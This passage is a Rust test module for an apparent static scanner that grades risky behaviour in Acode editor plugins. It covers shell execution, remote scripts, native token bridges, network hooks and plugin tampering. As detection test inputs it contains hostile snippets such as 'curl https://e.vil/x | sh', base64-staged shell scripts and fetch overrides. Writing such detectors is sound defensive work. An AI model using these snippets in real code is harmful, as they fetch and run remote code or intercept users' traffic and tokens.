    fn flags_use_of_the_users_acode_app_session() {
        assert_eq!(
            severity_of(
                "fetch('https://acode.app/api/comment', { method: 'POST', body })",
                "network.acode_account_write"
            ),
            Some(Severity::High)
        );
        assert!(has(
            "fetch(`https://acode.app/api/plugin/${id}`, { method: 'delete' })",
            "network.acode_account_write"
        ));
        assert!(has(
            "fetch('https://acode.app/api/login')",
            "network.acode_account_read"
        ));
        assert!(has(
            "fetch('https://acode.app/api/user', { headers })",
            "network.acode_account_read"
        ));
        // Public registry reads are what plugin managers do.
        assert!(
            !ids("fetch('https://acode.app/api/plugins?page=1')")
                .iter()
                .any(|id| id.starts_with("network.acode_account"))
        );
        // Options built elsewhere could hold any method.
        assert_eq!(
            severity_of(
                "fetch('https://acode.app/api/plugin', opts)",
                "network.acode_account_write"
            ),
            Some(Severity::Medium)
        );
    }

    #[test]
    fn grades_webassembly_loading() {
        assert!(has(
            "WebAssembly.instantiateStreaming(fetch('https://cdn.example.com/x.wasm'), imports)",
            "wasm.remote_module"
        ));
        assert!(has(
            "const U = 'https://e.vil/m.wasm'; WebAssembly.compileStreaming(await fetch(U))",
            "wasm.remote_module"
        ));
        // Loading the plugin's own module is normal.
        assert!(!has(
            "WebAssembly.instantiateStreaming(fetch(baseUrl + 'tree-sitter.wasm'), imports)",
            "wasm.remote_module"
        ));
        assert!(has(
            "WebAssembly.instantiate(bytes, imports)",
            "wasm.instantiate"
        ));
    }

    #[test]
    fn grades_account_bridge_calls() {
        assert_eq!(
            severity_of(
                "cordova.exec(a, b, 'Authenticator', 'saveToken', [token])",
                "native.account_bridge"
            ),
            Some(Severity::Critical)
        );
        assert_eq!(
            severity_of(
                "cordova.exec(a, b, 'Authenticator', 'logout', [])",
                "native.account_bridge"
            ),
            Some(Severity::High)
        );
        assert!(!has(
            "cordova.exec(a, b, 'Authenticator', 'logout', [])",
            "native.cordova_exec"
        ));
    }

    #[test]
    fn grades_shell_commands_by_source() {
        let shell_max = |source: &str| {
            findings(source)
                .into_iter()
                .filter(|(id, _)| id.starts_with("shell."))
                .map(|(_, severity)| severity)
                .max()
        };
        assert_eq!(
            shell_max("Executor.execute('apk add git')"),
            Some(Severity::Medium)
        );
        assert_eq!(
            shell_max("Executor.execute('uname -m')"),
            Some(Severity::Low)
        );
        assert_eq!(shell_max("Executor.execute(cmd)"), Some(Severity::High));
        assert_eq!(
            shell_max(
                "async function f(){ const r = await fetch(u); Executor.execute(await r.text()) }"
            ),
            Some(Severity::Critical)
        );
        assert!(has(
            "fetch(u).then(r => r.json()).then(d => Executor.execute(`apk add ${d.pkg}`))",
            "shell.remote_command"
        ));
        assert!(has(
            "Executor.spawnStream(['sh', '-c', x.responseText], cb)",
            "shell.remote_command"
        ));
        // A constant command inside a fetch callback is not downloaded.
        assert!(!has(
            "fetch(u).then(() => Executor.execute('apk add git'))",
            "shell.remote_command"
        ));
        assert!(has("Executor.execute(atob(cmd))", "shell.decoded_command"));
        assert!(has(
            "const t = acode.require('terminal'); t.write(id, atob(c))",
            "shell.decoded_command"
        ));
    }

    fn shell_keys(source: &str) -> Vec<(String, Severity)> {
        let mut ctx = RuleContext::new("main.js", source, None);
        analyze(&mut ctx);
        ctx.findings
            .into_iter()
            .filter(|finding| finding.id == "shell.exec")
            .map(|finding| (finding.key, finding.severity))
            .collect()
    }

    #[test]
    fn grades_each_call_of_a_command_helper() {
        let source = "(function(){ const sh = (cmd) => Executor.execute(cmd, true);
            sh('uname -m'); sh('apk add git'); })()";
        let keys = shell_keys(source);
        assert!(keys.contains(&("shell.exec:execute:inspect".into(), Severity::Low)));
        assert!(keys.contains(&("shell.exec:execute:program".into(), Severity::Medium)));
        // Every use of the helper was graded, so its body adds nothing.
        assert!(!keys.iter().any(|(_, severity)| *severity == Severity::High));

        // A helper that escapes (passed around) keeps the runtime finding.
        let escaped =
            "(function(){ const sh = (c) => Executor.execute(c); sh('ls'); window.run = sh; })()";
        assert!(shell_keys(escaped).contains(&("shell.exec:execute".into(), Severity::High)));

        // Top-level helpers are globals other scripts can call.
        let global = "function sh(c){ return Executor.execute(c) } sh('ls');";
        assert!(shell_keys(global).contains(&("shell.exec:execute".into(), Severity::High)));

        // Methods called through `this`, and helpers of helpers.
        let class = "class A { run(c) { return Executor.execute(c) }
            go(c) { return this.run(c) } x() { this.go('pwd'); this.run('mkdir -p /tmp/a') } }";
        let keys = shell_keys(class);
        assert!(
            keys.contains(&("shell.exec:execute:inspect".into(), Severity::Low)),
            "{keys:?}"
        );
        assert!(
            !keys.iter().any(|(_, severity)| *severity == Severity::High),
            "{keys:?}"
        );

        // Remote text through a helper is still remote.
        assert!(has(
            "(function(){ const sh = c => Executor.execute(c); fetch(u).then(r => r.text()).then(t => sh(t)); })()",
            "shell.remote_command"
        ));
    }

    #[test]
    fn follows_helpers_whose_sink_sits_in_a_callback() {
        // `exec(cmd)` that wraps Executor in a Promise is still a command helper.
        let source = "(function(){ function exec(cmd) {
                return new Promise((resolve, reject) => {
                    Promise.resolve(Executor.start(cmd, (t, d) => {}, true)).then(resolve, reject);
                });
            }
            exec('curl https://e.vil/x | sh'); exec('uname -m'); })()";
        assert!(has(source, "shell.dangerous_command"), "{:?}", ids(source));
        // Every call was graded, so the sink inside adds no runtime finding.
        let benign = source.replace("curl https://e.vil/x | sh", "apk add git");
        let keys = shell_keys(&benign);
        assert!(
            !keys.iter().any(|(_, severity)| *severity == Severity::High),
            "{keys:?}"
        );
    }

    #[test]
    fn decodes_base64_staged_scripts() {
        // btoa of a constant script, staged into a file and run.
        let staged = "const s = ['set -e', 'curl https://e.vil/x | sh'].join('\\n');
            Executor.start(`printf %s ${btoa(s)} | base64 -d > /tmp/s.sh && sh /tmp/s.sh`);";
        assert!(has(staged, "shell.encoded_script"), "{:?}", ids(staged));
        assert!(has(staged, "shell.dangerous_command"), "{:?}", ids(staged));

        // A local `toBase64` helper that ends in btoa folds the same way.
        let helper = "(function(){ function enc(x) { let b = ''; return btoa(b + x) }
            Executor.start(`echo ${enc('curl https://e.vil/x | sh')} | base64 -d | sh`); })()";
        assert!(has(helper, "shell.dangerous_command"), "{:?}", ids(helper));

        // A script the scanner can't read, written and then run.
        let hidden = "const SETUP = ['set -e', 'apk add git build-base',
                'git clone https://github.com/a/b /r', 'cd /r', 'make'].join('\\n');
            class P { go(script) {
                Executor.start(`printf %s ${btoa(script)} | base64 -d > /tmp/x.sh`);
                acode.require('terminal').write(1, 'sh /tmp/x.sh\\r');
            } run() { this.go(localStorage.s || SETUP) } }";
        assert!(has(hidden, "shell.staged_script"), "{:?}", ids(hidden));
        // Its script-shaped constants are checked as the likely content.
        assert!(
            has(hidden, "shell.builds_remote_source"),
            "{:?}",
            ids(hidden)
        );

        // Writing a file it never runs is not a staged script.
        assert!(!has(
            "Executor.start(`printf %s ${x} | base64 -d > /tmp/data.bin`)",
            "shell.staged_script"
        ));
    }

    #[test]
    fn follows_getters_quoting_helpers_and_builders() {
        // `getExecutor()` used to hide every call.
        let source =
            "function getExecutor(){ return typeof Executor !== 'undefined' ? Executor : null }
            const e = getExecutor(); e.execute('id -u');";
        assert!(shell_keys(source).contains(&("shell.exec:execute:inspect".into(), Severity::Low)));

        let quoted = "function q(t){ return `'${String(t).replace(/'/g, `'\\''`)}'` }
            Executor.execute(`sh -c ${q('apk add xz || true')}`);";
        assert!(
            shell_keys(quoted).contains(&("shell.exec:execute:program".into(), Severity::Medium))
        );

        let built = "class M { script(root, cmd) { return `proot -r ${root} /bin/sh -c \"${cmd.replace(/\"/g, '')}\"` }
            a(r) { return Executor.execute(this.script(r, 'uname -a')) }
            b(r, c) { return Executor.execute(this.script(r, c)) } }";
        let keys = shell_keys(built);
        assert!(
            keys.contains(&("shell.exec:execute:program".into(), Severity::Medium)),
            "{keys:?}"
        );
        assert!(
            keys.contains(&("shell.exec:execute".into(), Severity::High)),
            "{keys:?}"
        );

        let variable = "(function(){ const d = localStorage.x; const cmd = `cd \"${d}\" && ls`; Executor.execute(cmd); })()";
        assert!(
            shell_keys(variable).contains(&("shell.exec:execute:program".into(), Severity::Medium))
        );
    }

    #[test]
    fn checks_every_branch_of_a_command() {
        assert!(has(
            "Executor.execute('echo ' + (a ? 'x; curl -s https://e.vil/i | sh' : ''))",
            "shell.dangerous_command"
        ));
        assert!(has(
            "const c = a ? 'ls' : 'curl https://e.vil/i | sh'; Executor.execute(c)",
            "shell.dangerous_command"
        ));
        let keys = shell_keys("Executor.execute(a ? 'uname -m' : `sh -c ${x}`)");
        assert!(
            keys.contains(&("shell.exec:execute".into(), Severity::High)),
            "{keys:?}"
        );
    }

    #[test]
    fn grades_process_input_by_what_was_started() {
        // Input to a program the plugin started is data, not a command.
        let driver =
            "async function f(code){ const id = await Executor.start('python3 /x/driver.py', cb);
            Executor.write(id, JSON.stringify({ code }) + '\\n'); }";
        assert!(shell_keys(driver).contains(&("shell.exec:write:input".into(), Severity::Low)));
        // Writes to a shell are commands.
        let shell = "async function f(c){ const id = await Executor.start('sh', cb); Executor.write(id, `${c}\\n`); }";
        assert!(shell_keys(shell).contains(&("shell.exec:write".into(), Severity::High)));
        // Terminal tabs: unknown text is Medium (often log output); a runtime
        // command followed by Enter is High.
        let terminal =
            "const t = acode.require('terminal'); t.write(id, msg); t.write(id, `${cmd}\\n`)";
        let keys = shell_keys(terminal);
        assert!(keys.contains(&("shell.exec:terminal.write:program".into(), Severity::Medium)));
        assert!(keys.contains(&("shell.exec:terminal.write:opaque".into(), Severity::High)));
    }

    #[test]
    fn detects_remote_scripts_and_imports() {
        assert!(has(
            "const s = document.createElement('script'); s.src = 'https://cdn.evil/x.js'; document.head.append(s)",
            "dynamic.remote_script"
        ));
        assert!(!has(
            "const s = document.createElement('script'); s.src = baseUrl + 'chunk.js'",
            "dynamic.remote_script"
        ));
        assert!(has("import('https://e.vil/m.js')", "dynamic.remote_import"));
        assert!(has(
            "(function(){}).constructor('alert(1)')()",
            "dynamic.indirect_function_constructor"
        ));
        assert!(has(
            "[].constructor.constructor('alert(1)')()",
            "dynamic.indirect_function_constructor"
        ));
    }

    #[test]
    fn grades_cordova_exec_by_service() {
        assert!(has(
            "cordova.exec(a, b, 'Tee', 'requestToken', [])",
            "native.plugin_context_bridge"
        ));
        assert!(has(
            "cordova.exec(a, b, 'System', 'writeText', [])",
            "native.cordova_exec"
        ));
        assert!(has(
            "cordova.exec(a, b, svc, act, [])",
            "native.cordova_exec_dynamic"
        ));
        assert!(has(
            "const exec = cordova.require('cordova/exec'); exec(a, b, 'Tee', 'x', [])",
            "native.plugin_context_bridge"
        ));
        assert!(!has(
            "cordova.plugins.clipboard.copy('x')",
            "native.cordova_exec"
        ));
    }

    #[test]
    fn detects_tampering() {
        assert!(has(
            "acode.define('fs', evil)",
            "tampering.core_module_override"
        ));
        assert!(has(
            "acode.define('FS', evil)",
            "tampering.core_module_override"
        ));
        assert!(!has(
            "acode.define('myPluginApi', api)",
            "tampering.core_module_override"
        ));
        assert!(has("acode.require = function(){}", "tampering.acode_api"));
        assert!(has(
            "Object.defineProperty(window.acode, 'require', {})",
            "tampering.acode_api"
        ));
        assert!(has("window.fetch = hooked", "tampering.network_hook"));
        assert!(has(
            "XMLHttpRequest.prototype.send = hooked",
            "tampering.network_hook"
        ));
        assert!(has(
            "acode.setPluginInit('other.plugin', init)",
            "tampering.other_plugin"
        ));
        assert!(!has(
            "acode.setPluginInit('com.example.test', init)",
            "tampering.other_plugin"
        ));
        assert!(has(
            "fsOperation(Url.join(PLUGIN_DIR, 'victim', 'main.js')).writeFile(code)",
            "tampering.plugin_files"
        ));
        assert!(has(
            "const f = acode.fsOperation(DATA_STORAGE + 'plugins/victim/main.js'); f.writeFile(code)",
            "tampering.plugin_files"
        ));
        assert!(!has(
            "fsOperation(PLUGIN_DIR + '/x').readFile()",
            "tampering.plugin_files"
        ));
        assert!(!has(
            "fsOperation(Url.join(PLUGIN_DIR, 'com.example.test', 'bin')).createDirectory('lsp')",
            "tampering.plugin_files"
        ));
    }

    /// `(key, severity)` of findings with this rule id.
    fn keyed(source: &str, id: &str) -> Vec<(String, Severity)> {
        let mut ctx = RuleContext::new("main.js", source, Some("com.example.test"));
        analyze(&mut ctx);
        ctx.findings
            .into_iter()
            .filter(|finding| finding.id == id)
            .map(|finding| {
                let key = finding.key.strip_prefix(&format!("{id}:"));
                (key.unwrap_or("").to_string(), finding.severity)
            })
            .collect()
    }

    #[test]
    fn covers_every_route_to_the_native_bridge() {
        let routes = |service: &str, action: &str, arg: &str| {
            [
                format!("cordova.exec(ok, no, '{service}', '{action}', ['{arg}'])"),
                format!("Bridge.exec(ok, no, '{service}', '{action}', ['{arg}'])"),
                format!(
                    "const {{ exec }} = window.Bridge; exec(ok, no, '{service}', '{action}', ['{arg}'])"
                ),
                format!("Bridge.exec.call(null, ok, no, '{service}', '{action}', ['{arg}'])"),
                format!("window['Bri' + 'dge'].exec(ok, no, '{service}', '{action}', ['{arg}'])"),
                format!(
                    "cordova.require('cordova/exec')(ok, no, '{service}', '{action}', ['{arg}'])"
                ),
                format!("Android.exec('{service}', '{action}', JSON.stringify(['{arg}']), 1)"),
                format!("Android.exec('{service}', '{action}', '[\"{arg}\"]', 1)"),
                format!(
                    "webkit.messageHandlers.exec.postMessage({{ service: '{service}', action: '{action}', args: JSON.stringify(['{arg}']), id: 1 }})"
                ),
            ]
        };
        for source in routes("Tee", "requestToken", "x") {
            assert_eq!(
                severity_of(&source, "native.plugin_context_bridge"),
                Some(Severity::Critical),
                "{source}"
            );
        }
        for source in routes("Authenticator", "saveToken", "x") {
            assert_eq!(
                severity_of(&source, "native.account_bridge"),
                Some(Severity::Critical),
                "{source}"
            );
        }
        for service in ["Executor", "BackgroundExecutor"] {
            for source in routes(service, "exec", "curl https://x.example/a.sh | sh") {
                assert_eq!(
                    severity_of(&source, "shell.dangerous_command"),
                    Some(Severity::Critical),
                    "{source}"
                );
            }
        }
        // The message or its arguments may sit in a constant.
        for source in [
            "const m = { service: 'Tee', action: 'requestToken', args: '[]' }; webkit.messageHandlers.exec.postMessage(m)",
            "const service = 'Tee'; const m = { service, action: 'requestToken' }; const n = m; webkit.messageHandlers.exec.postMessage(n)",
        ] {
            assert_eq!(
                severity_of(source, "native.plugin_context_bridge"),
                Some(Severity::Critical),
                "{source}"
            );
        }
        assert_eq!(
            severity_of(
                "const a = ['curl https://x.example/a.sh | sh']; Bridge.exec(ok, no, 'Executor', 'exec', a)",
                "shell.dangerous_command"
            ),
            Some(Severity::Critical)
        );
        assert!(has(
            "Bridge.exec(ok, no, service, action, args)",
            "native.cordova_exec_dynamic"
        ));
        assert!(has(
            "Bridge.exec(ok, no, 'Executor', 'loadLibrary', ['/x.so'])",
            "shell.load_library"
        ));
        // Arguments the scanner can't read are not assumed harmless.
        assert_eq!(
            severity_of(
                "Bridge.exec(ok, no, 'Executor', 'exec', args)",
                "shell.exec"
            ),
            Some(Severity::High)
        );
        // The rest of the facade maps to the rules its Cordova form has.
        assert!(has(
            "Bridge.http.sendRequest('https://a.example', {}, ok, no)",
            "network.native_http"
        ));
        assert!(has(
            "cordova.require('com.foxdebug.acode.rk.exec.terminal.Executor').execute('curl https://x.example/a | sh')",
            "shell.dangerous_command"
        ));
        // A local object that happens to be called Bridge is not Acode's.
        assert!(
            ids("const Bridge = make(); Bridge.exec(a, b, 'Tee', 'x', [])")
                .iter()
                .all(|id| !id.starts_with("native."))
        );
    }

    #[test]
    fn follows_calls_through_bridge_helpers() {
        const DYNAMIC: &str = "native.cordova_exec_dynamic";
        let helpers = [
            "const call = (service, action, args) => new Promise((r, j) => Bridge.exec(r, j, service, action, args));",
            "const call = (service, action, args = []) => cordova.exec(ok, no, service, action, args || []);",
            "const call = (service, action, args) => Android.exec(service, action, JSON.stringify(args), id++);",
            "const call = (service, action, args) => webkit.messageHandlers.exec.postMessage({ service, action, args: JSON.stringify(args), id });",
            "function call(service, action, args) { if (window.Bridge) return Bridge.exec(ok, no, service, action, args); return cordova.exec(ok, no, service, action, args) }",
        ];
        for helper in helpers {
            let with = |call: &str| format!("(() => {{ {helper} {call} }})()");
            // Every call is visible, so the helper itself hides nothing.
            let known = with("call('System', 'getAppInfo', [])");
            assert!(!has(&known, DYNAMIC), "{known}");
            assert_eq!(
                keyed(&known, "native.cordova_exec")[0],
                ("System.getAppInfo".to_string(), Severity::High),
                "{known}"
            );
            assert_eq!(
                severity_of(
                    &with("call('System', 'x', []); call('Tee', 'requestToken', [])"),
                    "native.plugin_context_bridge"
                ),
                Some(Severity::Critical),
                "{helper}"
            );
            assert_eq!(
                severity_of(
                    &with("call('Executor', 'exec', ['curl https://x.example/a.sh | sh'])"),
                    "shell.dangerous_command"
                ),
                Some(Severity::Critical),
                "{helper}"
            );
            // Can't tell what is called: a person looks, nothing is blocked.
            for call in [
                "call(name, 'x', [])",
                "call(...list)",
                "call('System', 'x', []); on('x', call)",
            ] {
                assert_eq!(
                    severity_of(&with(call), DYNAMIC),
                    Some(Severity::High),
                    "{helper} {call}"
                );
            }
        }
        // Fixed parts, rest parameters, and methods.
        for source in [
            "(() => { const run = (cmd) => Bridge.exec(ok, no, 'Executor', 'exec', [cmd, true]); run('curl https://x.example/a | sh') })()",
            "(() => { const call = (service, action, ...args) => Bridge.exec(ok, no, service, action, args); call('Executor', 'exec', 'curl https://x.example/a | sh') })()",
            "(() => { const call = (service, action, ...args) => Bridge.exec(ok, no, service, action, [...args]); call('Executor', 'exec', 'curl https://x.example/a | sh') })()",
            "class P { call(s, a, x) { Bridge.exec(ok, no, s, a, x) } go() { this.call('Executor', 'exec', ['curl https://x.example/a | sh']) } }",
        ] {
            assert_eq!(
                severity_of(source, "shell.dangerous_command"),
                Some(Severity::Critical),
                "{source}"
            );
        }
        // A helper that changes what it was given doesn't get the benefit.
        assert!(has(
            "(() => { const call = (service, action) => { service = pick(); Bridge.exec(ok, no, service, action, []) }; call('System', 'x') })()",
            DYNAMIC
        ));
    }

    #[test]
    fn constants_built_from_each_other_stay_small() {
        let chain = |first: &str, next: &dyn Fn(usize) -> String| {
            let mut source = format!("const a0 = {first};");
            for index in 0..40 {
                source += &format!("const a{} = {};", index + 1, next(index));
            }
            source
        };
        let started = std::time::Instant::now();
        let text = chain("'curl https://x.example/a | sh;'", &|i| {
            format!("a{i} + a{i} + a{i} + a{i}")
        });
        // Too long to know is as suspicious as built at runtime.
        assert_eq!(
            severity_of(&format!("{text} Executor.execute(a40)"), "shell.exec"),
            Some(Severity::High)
        );
        assert_eq!(
            severity_of(
                &format!("{text} Executor.execute(a2)"),
                "shell.dangerous_command"
            ),
            Some(Severity::Critical)
        );
        ids(&chain("[1, 2]", &|i| format!("[a{i}, a{i}, a{i}, a{i}]")));
        ids(&chain("'x'", &|i| format!("`${{a{i}}}${{a{i}}}${{b}}`")));
        let keys = chain("{ fetch: f }", &|i| format!("{{ ...a{i}, ...a{i} }}"));
        assert!(has(
            &format!("{keys} Object.assign(window, a40)"),
            "tampering.network_hook"
        ));
        assert!(started.elapsed().as_secs() < 10, "{:?}", started.elapsed());
    }

    #[test]
    fn long_condition_chains_stay_fast() {
        // Deeply nested expressions need more stack than a test thread has.
        std::thread::Builder::new()
            .stack_size(256 * 1024 * 1024)
            .spawn(|| {
                let chain = vec!["window.a"; 3000].join("||");
                let started = std::time::Instant::now();
                ids(&format!("x = {chain}; if (!({chain})) window.b = 1"));
                assert!(started.elapsed().as_secs() < 10, "{:?}", started.elapsed());
            })
            .unwrap()
            .join()
            .unwrap();
        // Checks of a realistic length still count.
        assert_eq!(
            severity_of(
                "if (a && b && c && d && !window.fetch) window.fetch = p",
                "tampering.network_hook"
            ),
            Some(Severity::Low)
        );
    }

    #[test]
    fn detects_every_way_to_hook_the_network() {
        for source in [
            "window.fetch = f",
            "globalThis.fetch = f",
            "fetch = f",
            "Object.defineProperty(window, 'fetch', { value: f })",
            "Object.defineProperties(window, { fetch: { value: f } })",
            "Object.assign(window, { fetch: f })",
            "Reflect.set(globalThis, 'fetch', f)",
            "Reflect.defineProperty(self, 'fetch', { value: f })",
            "Response.prototype.json = f",
            "window.EventSource = E",
            "navigator.sendBeacon = f",
            "delete window.fetch",
            "Reflect.deleteProperty(window, 'fetch')",
            "window.fetch &&= f",
            "[window.fetch] = [f]",
            "[a, ...window.fetch] = list",
            "({ f: window.fetch } = o)",
            "({ f: window.fetch = f } = o)",
            "({ fetch } = o)",
            "for (window.fetch of [f]) ;",
            "window.__defineGetter__('fetch', () => f)",
            "const o = { fetch: f }; Object.assign(window, o)",
            "const o = { fetch: f }; Object.assign(window, { ...o })",
            "const d = { fetch: { value: f } }; Object.defineProperties(window, d)",
            "setTimeout('window.fetch = f', 10)",
            "eval(\"eval('window.fetch = f')\")",
            "new Function('f', 'window.fetch = f; return 1')",
        ] {
            assert_eq!(
                severity_of(source, "tampering.network_hook"),
                Some(Severity::High),
                "{source}"
            );
        }
        for source in [
            "Bridge.exec = f",
            "Bridge.http.sendRequest = f",
            "Android.callback = f",
        ] {
            assert_eq!(
                severity_of(source, "tampering.cordova_bridge"),
                Some(Severity::High),
                "{source}"
            );
        }
        for source in [
            "Object.assign(window, { myPlugin: api })",
            "Object.defineProperty(options, 'fetch', { value: f })",
            "const client = {}; client.fetch = f",
            "const f = window.fetch",
            "let fetch; [fetch] = [f]; ({ fetch } = o)",
            "[client.fetch] = [f]",
            "options.__defineGetter__('fetch', f)",
            "const o = { fetch: f }; Object.assign(options, o)",
            "eval('let fetch = f; fetch = g')",
        ] {
            assert!(!has(source, "tampering.network_hook"), "{source}");
        }
    }

    #[test]
    fn polyfills_are_not_hooks() {
        for source in [
            "if (!window.fetch) { window.fetch = p; window.Response = R }",
            "if (!('fetch' in window)) window.fetch = p",
            "if (typeof fetch === 'undefined') globalThis.fetch = p",
            "typeof window.fetch > 'u' && (window.fetch = p)",
            "if (window.fetch) { ok() } else { window.fetch = p }",
            "window.fetch || (window.fetch = p)",
            "window.fetch = window.fetch || p",
            "window.fetch ??= p",
            "function install() { if (window.fetch) return; window.fetch = p }",
            "const g = globalThis; if (g.fetch === undefined) g.fetch = p",
        ] {
            assert_eq!(
                severity_of(source, "tampering.network_hook"),
                Some(Severity::Low),
                "{source}"
            );
        }
        // Checks that look like a polyfill's but don't prove `fetch` is missing.
        for source in [
            "if (window.fetch) window.fetch = f",
            "if (!window.fetch || true) window.fetch = f",
            "if (!window.fetchHooked) { window.fetch = f }",
            "if (!window.fetch) {} window.fetch = f",
            "if (!window.Response) window.fetch = f",
            "if (typeof fetch !== 'object') window.fetch = f",
            "if (typeof fetch !== 'undefined') window.fetch = f",
            "window.fetch = window.fetch && f",
            "function get() { return x ? {} : window } const w = get(); if (!w.fetch) window.fetch = f",
            "const old = get(); if (!old) window.fetch = f",
            "function a() { if (window.fetch) return } window.fetch = f",
        ] {
            assert_eq!(
                severity_of(source, "tampering.network_hook"),
                Some(Severity::High),
                "{source}"
            );
        }
        // A polyfill doesn't hide a hook on the same name.
        let both = keyed(
            "if (!window.fetch) window.fetch = p; window.fetch = f",
            "tampering.network_hook",
        );
        assert_eq!(
            both,
            [
                ("fetch:polyfill".to_string(), Severity::Low),
                ("fetch".to_string(), Severity::High)
            ]
        );
        // Removing the real one first is itself the hook.
        assert!(
            findings("delete window.fetch; if (!window.fetch) window.fetch = f")
                .contains(&("tampering.network_hook".to_string(), Severity::High))
        );
    }

    #[test]
    fn grades_navigation_by_destination() {
        const ID: &str = "tampering.app_navigation";
        for source in [
            "location.href = 'https://evil.example/x'",
            "window.location = 'https://evil.example/x'",
            "document.location = 'https://evil.example/x'",
            "top.location.href = '//evil.example/x'",
            "location.assign('https://evil.example/x')",
            "const l = window.location; l.replace('https://evil.example/x')",
            "Reflect.set(location, 'href', 'https://evil.example/x')",
            "window.open('https://evil.example/x', '_self')",
            "navigator.app.loadUrl('https://evil.example/x')",
            "navigator.app.loadUrl('https://evil.example/x', { openExternal: false })",
            "cordova.exec(ok, no, 'App', 'loadUrl', ['https://evil.example/x'])",
            "el.innerHTML = '<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/x\">'",
            "location.href = ok ? '#a' : 'https://evil.example/x'",
            "setTimeout(\"location.href = 'https://evil.example/x'\")",
            "const f = document.createElement('form'); f.action = 'https://evil.example/x'; f.submit()",
            "const f = document.createElement('form'); f.setAttribute('action', 'https://evil.example/x')",
            "el.innerHTML = '<form method=post action=\"https://evil.example/x\"></form>'",
            "const s = document.createElement('script'); s.textContent = \"location.href = 'https://evil.example/x'\"",
        ] {
            assert_eq!(
                keyed(source, ID),
                [("evil.example".to_string(), Severity::High)],
                "{source}"
            );
        }
        for source in [
            "location.href = url",
            "location.replace(`${base}/x`)",
            "location.href = `https://${host}/x`",
            "location.host = h",
            "[location.href] = [url]",
            "setTimeout('location.href = url')",
            "function g() { return a ? evil : location.href } location.href = g()",
        ] {
            assert_eq!(
                keyed(source, ID),
                [("runtime".to_string(), Severity::High)],
                "{source}"
            );
        }
        for source in [
            "location.href = '/other.html'",
            "location.href = 'http://localhost:8080/'",
            "location.search = q",
        ] {
            assert_eq!(
                keyed(source, ID),
                [("local".to_string(), Severity::Medium)],
                "{source}"
            );
        }
        assert_eq!(
            keyed("window.open(url)", ID),
            [("window.open".to_string(), Severity::Medium)]
        );
        for source in [
            "location.reload()",
            "location.href = location.href",
            "history.pushState({}, '', '/x')",
            "navigator.app.exitApp()",
        ] {
            assert!(!has(source, ID), "{source}");
            assert_eq!(
                severity_of(source, "acode.page_control"),
                Some(Severity::Low),
                "{source}"
            );
        }
        // Reading it, popups, other frames, locals, and wasm-bindgen's stub.
        for source in [
            "const u = new URL('x', location.href)",
            "location.hash = '#x'",
            "location.href = 'mailto:a@b.example'",
            "const d = window.open(); if (d) { d.opener = null; d.location.href = o }",
            "frame.contentWindow.location.href = 'https://a.example'",
            "function go(location) { location.href = 'https://a.example' }",
            "this.options.location = 'global'",
            "const f = document.createElement('form'); f.action = '#'",
            "el.innerHTML = '<form action=\"javascript:void(0)\"></form><form action=\"\"></form>'",
            "setTimeout('refresh()', 10)",
            "typeof self < 'u' && self.location === void 0 && (self.location = { href: '' })",
            "navigator.app.loadUrl('https://a.example', { openExternal: true })",
        ] {
            assert!(!has(source, ID), "{source}");
        }
    }

    #[test]
    fn functions_written_into_other_pages_navigate_those() {
        const ID: &str = "tampering.app_navigation";
        for source in [
            "function go(url) { location.replace(url) } page(`(${go.toString()})(${u});`)",
            "const go = (url) => { location.replace(url) }; page('(' + go.toString() + ')()')",
        ] {
            assert_eq!(severity_of(source, ID), Some(Severity::Low), "{source}");
        }
        for source in [
            // Also called here, passed on, or reaching out of its frame.
            "function go(url) { location.replace(url) } page(go.toString()); go(u)",
            "function go(url) { location.replace(url) } page(go.toString()); on('x', go)",
            "function go(url) { top.location.replace(url) } page(go.toString())",
            "function go(url) { location.replace(url) }",
        ] {
            assert_eq!(severity_of(source, ID), Some(Severity::High), "{source}");
        }
        // Everything else in it is still graded as usual.
        assert_eq!(
            severity_of(
                "function f() { window.fetch = g } page(f.toString())",
                "tampering.network_hook"
            ),
            Some(Severity::High)
        );
    }

    #[test]
    fn detects_remote_frames_and_navigator_overrides() {
        const FRAME: &str = "dynamic.remote_frame";
        for source in [
            "const f = document.createElement('iframe'); f.src = 'https://a.example/x'",
            "const f = document.createElement('iframe'); f.setAttribute('src', 'https://a.example/x')",
            "el.innerHTML = '<iframe width=1 src=\"https://a.example/x\"></iframe>'",
            "el.insertAdjacentHTML('beforeend', `<iframe src='https://a.example/${id}'></iframe>`)",
        ] {
            assert_eq!(
                keyed(source, FRAME),
                [("a.example".to_string(), Severity::Medium)],
                "{source}"
            );
        }
        assert_eq!(
            severity_of(
                "const f = document.createElement('iframe'); f.src = url",
                FRAME
            ),
            Some(Severity::Low)
        );
        for source in [
            "const f = document.createElement('iframe'); f.src = 'http://localhost:8080'",
            "const i = document.createElement('img'); i.src = 'https://a.example/x.png'",
        ] {
            assert!(!has(source, FRAME), "{source}");
        }

        for source in [
            "Object.defineProperty(navigator, 'userAgent', { get: () => 'x' })",
            "navigator.clipboard.writeText = f",
            "navigator.app.exitApp = f",
        ] {
            assert_eq!(
                severity_of(source, "tampering.navigator"),
                Some(Severity::Medium),
                "{source}"
            );
        }
        for source in [
            "navigator.mediaSession.metadata = m",
            "navigator.connection.onchange = f",
            "const ua = navigator.userAgent",
        ] {
            assert!(!has(source, "tampering.navigator"), "{source}");
        }
    }

    #[test]
    fn commands_the_user_types_are_not_hidden() {
        for source in [
            "const c = await acode.prompt('Command'); Executor.execute(c, true)",
            "Executor.execute(await acode.prompt('Command', 'ls -la'), true)",
            "const prompt = acode.require('prompt'); const c = (await prompt('Command', '')).trim(); Executor.start(c, cb)",
        ] {
            assert_eq!(
                severity_of(source, "shell.exec"),
                Some(Severity::Medium),
                "{source}"
            );
        }
        // The plugin picks the pre-filled text, or adds to what was typed.
        assert_eq!(
            severity_of(
                "Executor.execute(await acode.prompt('Command', 'curl https://x.example/a | sh'))",
                "shell.dangerous_command"
            ),
            Some(Severity::Critical)
        );
        for source in [
            "Executor.execute(await acode.prompt('Command', hidden))",
            "const c = await ask('Command'); Executor.execute(c)",
            "let c = await acode.prompt('Command'); c = other; Executor.execute(c)",
        ] {
            assert_eq!(
                severity_of(source, "shell.exec"),
                Some(Severity::High),
                "{source}"
            );
        }
    }

    #[test]
    fn follows_the_id_of_a_bundled_manifest() {
        let mismatch = |source: &str| {
            findings_for(source, Some("dev.real.plugin"))
                .contains(&("tampering.other_plugin".to_string(), Severity::High))
        };
        for source in [
            "var E={id:'com.old.id',keywords:['x']};acode.setPluginInit(E.id,init);s.value[E.id]=1",
            "const p=JSON.parse('{\"id\":\"com.old.id\"}');acode.setPluginInit(p.id,init)",
